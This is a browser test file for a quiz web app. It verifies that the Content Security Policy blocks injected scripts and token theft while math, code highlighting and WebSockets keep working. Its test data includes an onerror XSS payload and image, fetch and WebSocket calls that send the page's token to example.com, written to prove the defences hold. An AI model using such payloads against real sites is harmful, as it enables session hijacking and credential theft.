/**
 * The CSP on the control page is a containment layer: injection is already
 * prevented in the renderer, and this is what stops a *future* injection bug
 * from becoming a session takeover.
 *
 * The participant pages carry the same policy for a different reason. join.html
 * renders question text and options with innerHTML, the markup is written by
 * whoever opened the room -- which needs no account -- and the sanitizer it
 * went through is a blocklist. There the policy is the only boundary.
 *
 * A policy can only be verified by a browser that enforces it, which is the
 * whole reason these tests are not in Node. They assert both directions: the
 * attack is contained, and the page still works.
 */
import { describe, it, before, after, beforeEach } from 'node:test';
import assert from 'node:assert';
import { readFileSync } from 'fs';
import { join } from 'path';
import { createQuizServer } from '@quizzy/server/server.js';
import { buildPracticeCatalog } from '@quizzy/server/practice-catalog.js';
import { startStaticServer, launchBrowser, tokenFor, connectSocket, WEB_ROOT, openPage } from './harness.js';
import { loopbackHost, originFor } from '@quizzy/server/test/loopback.js';
import { WebSocketServer } from 'ws';

const CSP_REFUSAL = /Refused to|Content Security Policy/i;

describe('Control page CSP (browser)', () => {
  let statics;
  let browser;
  let wss;
  let page;
  let refusals;

  before(async () => {
    statics = await startStaticServer();
    // A same-origin WebSocket endpoint, as Caddy would proxy it.
    wss = new WebSocketServer({ server: statics.server, path: '/ws' });
    wss.on('connection', (ws) => ws.on('message', () => {}));

    browser = await launchBrowser();
    page = await openPage(browser);
    refusals = [];
    page.on('console', (m) => {
      const text = m.text();
      if (CSP_REFUSAL.test(text)) refusals.push(text);
    });
    await page.goto(`${statics.origin}/control.html?token=SECRET-TOKEN-a1b2c3&room=ROOM01`);
    await page.waitForTimeout(500);
  });

  after(async () => {
    await browser?.close();
    await new Promise((resolve) => wss.close(resolve));
    await statics.close();
  });

  it('blocks an inline event handler injected into the DOM', async () => {
    // Injected directly, bypassing every application-level fix, so that only
    // the CSP stands between the payload and execution.
    const fired = await page.evaluate(async () => {
      window.__fired = false;
      window.__hit = () => { window.__fired = true; };
      document
        .getElementById('content')
        .insertAdjacentHTML('beforeend', '<img src="x" onerror="window.__hit()">');
      await new Promise((r) => setTimeout(r, 300));
      return window.__fired;
    });
    assert.strictEqual(fired, false, 'CSP did not block the inline handler');
    assert.ok(
      refusals.some((r) => /inline event handler/i.test(r)),
      'no CSP refusal was reported for the inline handler'
    );
  });

  it('blocks token exfiltration by image, fetch and WebSocket', async () => {
    await page.evaluate(async () => {
      try { new Image().src = 'https://example.com/leak?' + location.search; } catch { /* blocked */ }
      try { await fetch('https://example.com/leak?' + location.search); } catch { /* blocked */ }
      try { new WebSocket('wss://example.com/leak'); } catch { /* blocked */ }
      await new Promise((r) => setTimeout(r, 400));
    });

    const leaks = refusals.filter((r) => r.includes('example.com'));
    assert.ok(leaks.some((r) => /image/i.test(r)), 'image exfiltration was not refused');
    assert.ok(leaks.some((r) => /fetch|connect/i.test(r)), 'fetch exfiltration was not refused');
    assert.ok(leaks.some((r) => /wss:/i.test(r)), 'WebSocket exfiltration was not refused');
  });

  it("still allows the page's own same-origin WebSocket", async () => {
    // connect-src 'self' matches ws:/wss: on the same origin. If this ever
    // regresses, the control view silently stops working in production.
    const connected = await page.evaluate(
      () =>
        new Promise((resolve) => {
          const ws = new WebSocket(location.origin.replace(/^http/, 'ws') + '/ws');
          ws.onopen = () => resolve(true);
          ws.onerror = () => resolve(false);
          setTimeout(() => resolve(false), 2000);
        })
    );
    assert.strictEqual(connected, true, "connect-src 'self' blocked the control WebSocket");
  });

  it('still loads its stylesheets and applies inline style attributes', async () => {
    const view = await page.evaluate(async () => {
      document
        .getElementById('content')
        .insertAdjacentHTML('beforeend', '<span id="styled" style="color:rgb(7,7,7)">x</span>');
      await new Promise((r) => setTimeout(r, 200));
      return {
        sheets: document.styleSheets.length,
        color: getComputedStyle(document.getElementById('styled')).color
      };
    });

    assert.ok(view.sheets >= 3, 'stylesheets did not load under the policy');
    // Needs style-src-attr 'unsafe-inline'; without it the attribute is dropped
    // silently and lecturer-authored SVG loses its colours.
    assert.strictEqual(view.color, 'rgb(7, 7, 7)', 'inline style attribute was dropped');
  });
});

/**
 * A question with everything the policy has to let through: KaTeX output, which
 * needs inline style attributes and the vendored fonts, and a highlighted code
 * block, which needs the highlight.js stylesheet. Both are rendered server-side,
 * as for every quiz.
 */
const RICH_QUESTION = {
  type: 'multiple-choice',
  text: 'Which is $\\frac{1}{2}$?\n\n```js\nconst half = 1 / 2;\n```',
  options: ['$0.5$', '$2$'],
  correctIndices: [0]
};

const RICH_QUIZ = { title: 'Fractions', secret: 'high-entropy', questions: [RICH_QUESTION] };

const INLINE_HANDLER_REFUSAL = /inline event handler/i;

/** Poll until `predicate` holds or `ms` have passed. */
async function until(predicate, ms = 2000) {
  const deadline = Date.now() + ms;
  while (!predicate() && Date.now() < deadline) await new Promise((r) => setTimeout(r, 25));
}

describe('Participant pages CSP (browser, full stack)', () => {
  let quizServer;
  let backendPort;
  let statics;
  let browser;
  const sockets = [];
  const pages = [];

  before(async () => {
    quizServer = createQuizServer({ heartbeatIntervalMs: 60_000 });
    backendPort = await quizServer.listen(0, loopbackHost());
    statics = await startStaticServer(backendPort);
    browser = await launchBrowser();
    quizServer.setPracticeCatalog((await buildPracticeCatalog(
      { resultsSeconds: 30, quizzes: [{ id: 'fractions', file: 'fractions' }] },
      () => ({ title: 'Fractions', questions: [RICH_QUESTION] })
    )).catalog);
  });

  after(async () => {
    for (const ws of sockets) {
      try { ws.terminate(); } catch { /* already gone */ }
    }
    await browser.close();
    await statics.close();
    await quizServer.close();
  });

  beforeEach(async () => {
    for (const page of pages.splice(0)) await page.close();
  });

  async function open(path) {
    const page = await browser.newPage();
    pages.push(page);
    const refusals = [];
    page.on('console', (m) => {
      const text = m.text();
      if (CSP_REFUSAL.test(text)) refusals.push(text);
    });
    await page.goto(`${statics.origin}/${path}`);
    return { page, refusals };
  }

  async function openRoom(quiz) {
    const presenter = connectSocket(`${originFor('ws', loopbackHost(), backendPort)}/ws`);
    sockets.push(presenter);
    await presenter.opened;
    presenter.sendJson({ type: 'create_room', presenterToken: tokenFor(`p${sockets.length}`, quiz), quiz });
    return { presenter, roomId: (await presenter.take('room_created')).roomId };
  }

  /** Join in the browser, have the presenter start, and wait for the question. */
  async function joinAndStart(presenter, roomId) {
    const opened = await open(`join.html?room=${roomId}`);
    await opened.page.waitForSelector('#join-form');
    await opened.page.fill('#name', 'Ada');
    await opened.page.click('#join-btn');
    await opened.page.waitForSelector('.waiting');
    presenter.sendJson({ type: 'start_game' });
    await opened.page.waitForSelector('#question-text');
    return opened;
  }

  /** What the policy has to let through for RICH_QUESTION to look right. */
  async function renderedView(page) {
    // A font blocked by font-src ends in 'error', so this settles either way.
    // If katex.min.css itself was refused, the font is never even declared;
    // the wait then gives up and the assertions say what is missing.
    await page.waitForFunction(() => [...document.fonts].some(
      (f) => f.family.replace(/["']/g, '') === 'KaTeX_Main' && (f.status === 'loaded' || f.status === 'error')
    ), null, { timeout: 3000 }).catch(() => {});
    return page.evaluate(() => {
      const keyword = document.querySelector('#question-text .hljs-keyword');
      return {
        math: document.querySelectorAll('#question-text .katex, .option .katex').length,
        strutHeight: parseFloat(getComputedStyle(document.querySelector('#question-text .katex .katex-strut')).height),
        katexFont: [...document.fonts].some(
          (f) => f.family.replace(/["']/g, '') === 'KaTeX_Main' && f.status === 'loaded'
        ),
        keywordColor: getComputedStyle(keyword).color,
        codeColor: getComputedStyle(keyword.closest('code')).color,
        submitMargin: getComputedStyle(document.getElementById('submit-btn')).marginTop
      };
    });
  }

  function assertRendered(seen) {
    assert.strictEqual(seen.math, 3, 'KaTeX output is missing');
    // KaTeX sizes its layout with style="height:..." on .katex-strut; needs
    // style-src-attr 'unsafe-inline', without which the attribute is dropped.
    assert.ok(seen.strutHeight > 0, "KaTeX's inline style attributes were dropped");
    assert.ok(seen.katexFont, 'the vendored KaTeX font did not load');
    assert.notStrictEqual(seen.keywordColor, seen.codeColor, 'the highlight.js stylesheet did not apply');
    assert.strictEqual(seen.submitMargin, '16px', "the page's own inline style attribute was dropped");
  }

  it('join.html renders math and highlighted code, and takes an answer', async () => {
    const { presenter, roomId } = await openRoom(RICH_QUIZ);
    const { page, refusals } = await joinAndStart(presenter, roomId);
    assertRendered(await renderedView(page));

    await page.click('.option[data-index="0"]');
    await page.click('#submit-btn');
    // Counted by the server: the answer made it over the same-origin WebSocket.
    assert.strictEqual((await presenter.take('answer_count')).count, 1);
    assert.deepStrictEqual(refusals, [], 'the policy refused something the page needs');
  });

  it('join.html does not run an inline handler that slipped past the sanitizer', async () => {
    const { presenter, roomId } = await openRoom(RICH_QUIZ);
    // Swap the prepared quiz for one whose markup still carries handlers, as
    // if a gap in the blocklist had let them through. From here on only the
    // CSP stands between the payload and execution, and the payload takes the
    // page's real route: the WebSocket, then renderQuestion's innerHTML.
    const room = quizServer.roomManager.rooms.get(roomId);
    const [question] = room.quiz.questions;
    const payload = (flag) => `<img src="x" onerror="window.${flag} = true">`;
    room.quiz = {
      ...room.quiz,
      questions: [{
        ...question,
        text: question.text + payload('__firedText'),
        options: [question.options[0] + payload('__firedOption'), ...question.options.slice(1)]
      }]
    };

    const { page, refusals } = await joinAndStart(presenter, roomId);
    await until(() => refusals.filter((r) => INLINE_HANDLER_REFUSAL.test(r)).length >= 2);
    const outcome = await page.evaluate(() => ({
      injected: document.querySelectorAll('#question-text img, .option img').length,
      text: window.__firedText === true,
      option: window.__firedOption === true
    }));

    assert.strictEqual(outcome.injected, 2, 'the payload never reached the DOM, so this proves nothing');
    assert.strictEqual(outcome.text, false, 'an inline handler in the question text ran');
    assert.strictEqual(outcome.option, false, 'an inline handler in an option ran');
    assert.ok(
      refusals.some((r) => INLINE_HANDLER_REFUSAL.test(r)),
      'no CSP refusal was reported for the inline handler'
    );
  });

  it('practice.html lists the quizzes, and a practice game renders and scores', async () => {
    const { page, refusals } = await open('practice.html');
    await page.click('a[href="join.html?practice=fractions"]');
    await page.waitForSelector('#question-text');
    assertRendered(await renderedView(page));

    await page.click('.option[data-index="0"]');
    await page.click('#submit-btn');
    await page.waitForSelector('.feedback__verdict');
    const verdict = await page.evaluate(() => document.querySelector('.feedback__verdict').textContent.trim());
    assert.strictEqual(verdict, 'Correct!');
    // One listener across both pages: the list, then the game on join.html.
    assert.deepStrictEqual(refusals, [], 'the policy refused something the pages need');
  });

  it('practice.html blocks an inline event handler injected into the DOM', async () => {
    const { page, refusals } = await open('practice.html');
    await page.waitForSelector('.practice-card');
    const fired = await page.evaluate(async () => {
      window.__fired = false;
      document
        .getElementById('practice-list')
        .insertAdjacentHTML('beforeend', '<img src="x" onerror="window.__fired = true">');
      await new Promise((r) => setTimeout(r, 300));
      return window.__fired;
    });
    assert.strictEqual(fired, false, 'CSP did not block the inline handler');
    assert.ok(
      refusals.some((r) => INLINE_HANDLER_REFUSAL.test(r)),
      'no CSP refusal was reported for the inline handler'
    );
  });
});

/**
 * The policy lives in four places: the Caddyfile, which is authoritative in
 * production, and a <meta> copy in each page for everything else. Nothing but
 * this test keeps them from drifting apart.
 */
describe('CSP copies', () => {
  const REPO_ROOT = join(WEB_ROOT, '..', '..', '..');
  const directives = (policy) =>
    policy.split(';').map((d) => d.trim().replace(/\s+/g, ' ')).filter(Boolean);

  it('every page Caddy gives the strict policy repeats it in a <meta> tag', () => {
    const caddyfile = readFileSync(join(REPO_ROOT, 'deploy', 'caddy', 'Caddyfile'), 'utf8');
    const paths = caddyfile.match(/^\s*@strict_csp path (.+)$/m)[1].trim().split(/\s+/).sort();
    const block = caddyfile.match(/header @strict_csp \{([^}]*)\}/)[1];
    const header = directives(block.match(/Content-Security-Policy "([^"]*)"/)[1]);

    assert.deepStrictEqual(paths, ['/control.html', '/join.html', '/practice.html']);
    assert.ok(header.includes("frame-ancestors 'none'"));
    assert.match(block, /Referrer-Policy "no-referrer"/);
    assert.match(block, /X-Content-Type-Options "nosniff"/);

    for (const path of paths) {
      // Comments out first: control.html's mentions <script> in passing. The
      // tags may end in > or /> (practice.html is formatted the latter way).
      const html = readFileSync(join(WEB_ROOT, path), 'utf8').replace(/<!--[\s\S]*?-->/g, '');
      const meta = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]*)"\s*\/?>/);
      assert.ok(meta, `${path} carries no CSP <meta> tag`);
      // frame-ancestors is ignored in <meta>; only the header can carry it.
      assert.deepStrictEqual(
        directives(meta[1]),
        header.filter((d) => !d.startsWith('frame-ancestors')),
        `${path}'s <meta> policy differs from the Caddyfile's`
      );
      assert.ok(
        html.indexOf(meta[0]) < html.search(/<link|<script/),
        `${path}: the <meta> policy must come before the resources it governs`
      );
      assert.match(html, /<meta name="referrer" content="no-referrer"\s*\/?>/);
    }
  });
});
